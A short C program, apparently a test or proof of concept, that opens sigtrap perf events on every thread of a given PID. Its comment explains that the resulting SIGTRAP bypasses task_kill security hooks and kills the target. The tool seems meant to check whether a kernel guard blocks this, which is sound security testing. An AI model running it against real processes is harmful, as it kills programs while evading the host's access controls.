/* perf_sigtrap PID: one perf event with sigtrap=1 (a task-clock software
 * event, remove_on_exec) on every thread of PID. On overflow the kernel
 * sends SIGTRAP with force_sig_perf(), which no task_kill hook sees, and with
 * CAP_PERFMON and CAP_KILL perf_event_open makes no ptrace check: unguarded,
 * the target dies of SIGTRAP within milliseconds. Prints one line per thread
 * and "opened N", N the events the kernel let it open. */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <linux/perf_event.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

int main(int argc, char **argv)
{
	char dir[64];
	struct dirent *e;
	int opened = 0;
	DIR *d;

	if (argc != 2)
		return 2;
	snprintf(dir, sizeof(dir), "/proc/%s/task", argv[1]);
	d = opendir(dir);
	if (!d) {
		perror(dir);
		return 1;
	}
	while ((e = readdir(d))) {
		struct perf_event_attr a;
		int tid = atoi(e->d_name);
		long fd;

		if (tid <= 0)
			continue;
		memset(&a, 0, sizeof(a));
		a.size = sizeof(a);
		a.type = PERF_TYPE_SOFTWARE;
		a.config = PERF_COUNT_SW_TASK_CLOCK;
		a.sample_period = 1000;
		a.sigtrap = 1;
		a.remove_on_exec = 1;
		fd = syscall(SYS_perf_event_open, &a, tid, -1, -1, 0);
		printf("thread %d: %s\n", tid, fd < 0 ? strerror(errno) : "opened");
		if (fd >= 0)
			opened++;
	}
	closedir(d);
	sleep(2);
	printf("opened %d\n", opened);
	return 0;
}
